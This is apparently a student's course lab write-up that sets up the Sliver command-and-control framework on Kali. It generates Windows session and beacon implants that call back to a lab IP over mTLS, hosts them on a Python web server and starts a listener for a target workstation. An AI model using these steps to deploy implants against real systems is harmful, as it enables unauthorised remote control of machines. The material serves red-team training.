Initial Kali config

![{6A41E9E6-B13D-4622-8C80-873273F9AE18}](https://github.com/user-attachments/assets/3da6b2ff-6162-4026-911d-807dca0c6f62)

![{B1F05965-580C-4402-BB34-53D1A21DAB61}](https://github.com/user-attachments/assets/87a60ace-f0ac-4a2c-b23b-2a2010ab060c)

update with ```sudo apt update```

![{C71B984B-2E6D-4F77-8349-6EB22653DE90}](https://github.com/user-attachments/assets/50ff6c15-6dbe-4aae-ac9b-7e26805fbfdd)

Installing Silver C2 with ```sudo apt install sliver```

![{D651E001-69DC-4577-8932-82EEFCCA541B}](https://github.com/user-attachments/assets/bf5abf19-28f1-470f-bed6-b68759c09c0d)

It can take a while

![{49C9CCB9-1FD7-474E-B840-7856D10C7CD6}](https://github.com/user-attachments/assets/00b7afe8-53de-480e-afca-bfb5d8d350b2)

open a new tab, start sliver server with the command ```sliver-server```

![{40EF1275-03CD-420E-A707-C4AEF41BB226}](https://github.com/user-attachments/assets/06801dc9-239a-4a71-a26d-28c39fb30c93)

we enter multiplayer mode with ```multiplayer```

![{0411B93A-5108-49B4-BF36-F646709D874D}](https://github.com/user-attachments/assets/4e08bc48-17a3-43f3-aaed-5e51c1ddfd82)

and we run ```jobs``` to see if the server is ready

If it looks like this, it's ready to go!

![{E023DBC9-6450-4DA3-98EE-403D3617B9B2}](https://github.com/user-attachments/assets/f2fb4038-7282-4c9c-905a-0768ed6e3cb8)

## Deliverable #1.1 - What is the protocol and port number that the server is running on and can we change it to something different?

The server is running using tcp on port 31337. The only way I could find to change it to another port was by editing ```/home/champuser/.sliver/configs/server.json```

and change this value to the port that you want

![image](https://github.com/user-attachments/assets/f1af47e9-c30f-4e9e-af66-abf55868857b)

Then we need to run sliver-server in daemon mode, which does not give us an interactive console. However, if we connect using a client, we can see that it is running on this new port 12345

New Client

We create a new client with ```new-operator -n simlab -l 10.0.5.110``` (don't use this IP, add your own)

![image](https://github.com/user-attachments/assets/d223c850-da6a-46b5-9513-8796640436b2)

In a new terminal tab, import the Sliver client configuration with ```sliver-client import /home/champuser/simlab_....```

![image](https://github.com/user-attachments/assets/18b4022d-cb9d-4e4b-b2bf-86eabd423e67)

You should now be able to connect with ```sliver-client```

![image](https://github.com/user-attachments/assets/fcd8dadc-fdcb-4a61-9d3d-98689b028d53)

Check for active sessions with ```sessions```

![image](https://github.com/user-attachments/assets/f1f93737-7040-4164-97fc-18c91e161c72)

# Task #2 – Creating and Using Implants

Create profile for session implant with ```profiles new --mtls 10.0.5.110 --format exe --os windows --arch amd64 windows-session```

![image](https://github.com/user-attachments/assets/0890202d-9662-491d-aced-a38a16b3b7e6)

(make sure you use your own IP address in place of this one)

Now we will create the beacon profile with ```profiles new beacon --mtls 10.0.5.110 --format exe --seconds 5 --jitter 3 --os windows --arch amd64 windows-beacon```

![image](https://github.com/user-attachments/assets/382a06fd-cbf7-47d2-bf7f-72ab5cc63ff6)

## Deliverable 2.1 - Submit a screenshot showing the successful creation of the two profiles mentioned above. Your screenshot should show something similar to what is seen in figure 2.1

![image](https://github.com/user-attachments/assets/e3de0ae3-809d-4185-b788-0cb8992c24d1)

Generating Implants & Starting a Web Server

We use two commands to generate a session and beacon implant:

```profiles generate --save ~/Public/imp1.exe windows-session```

and

```profiles generate --save ~/Public/beacon1.exe windows-beacon```

![image](https://github.com/user-attachments/assets/126b3b3b-fe6d-492c-b719-fccc8c6723c7)

Now open a third terminal and navigate to ~/Public with ```cd Public```

![image](https://github.com/user-attachments/assets/a18251af-ca7c-40f8-a086-1530cdf3b04c)

and run the command ```file imp1.exe beacon1.exe```to check for the implants we just created

## Deliverable 2.2# - Submit a screenshot similar to what is seen in figure 2.5 that shows the type of implants you just created.

![image](https://github.com/user-attachments/assets/17f00749-4462-4244-bceb-d67c931f3d8a)

Start up the web server with ```sudo python3 -m http.server 80```

![image](https://github.com/user-attachments/assets/bc4f997a-fbfd-4c3a-a7ca-564b80840ad4)

Test connection to server...

![image](https://github.com/user-attachments/assets/5b0bbe3c-431c-4655-8738-52b840718913)

Preparing a directory for our files: run ```sudo mkdir /var/www/html/files``` to create it

Copy the two executables from ~/Public to /var/www/html/files using the command ```sudo cp ~/Public/*.exe /var/www/html/files```

![image](https://github.com/user-attachments/assets/dda156e0-f9f3-400e-adde-5964e030486c)

Let's make sure we have the proper permissions on the directory and the files with ```sudo chmod -R 755 /var/www/html/files/```

![image](https://github.com/user-attachments/assets/14c81711-bbfe-4096-8e2f-20c19516be35)

# Task 3 - Interacting with Our Sessions

Back on the client window, see what sessions are available with ```sessions```

No sessions so far

![image](https://github.com/user-attachments/assets/6d0465b6-c490-40e3-9132-73d486d2be8b)

On the server, activate MTLS listener with ```mtls```

![image](https://github.com/user-attachments/assets/d84d0607-2d78-467b-8580-b5852e474c12)

Now, we will be testing this with the windows workstation **wks1.** Use it to connect to your kali VM

It didn't work because my python webserver was still running out of my Public folder

![image](https://github.com/user-attachments/assets/8b2abb99-4d9f-4364-b2ae-9ce403406f1b)

I needed to re-run it from /var/www/html

![image](https://github.com/user-attachments/assets/bf8b2ef2-a0a5-46a9-87b1-19ea09ac8457)

![image](https://github.com/user-attachments/assets/737936a1-812c-43f5-b94c-3bc7ca20ce95)

Down
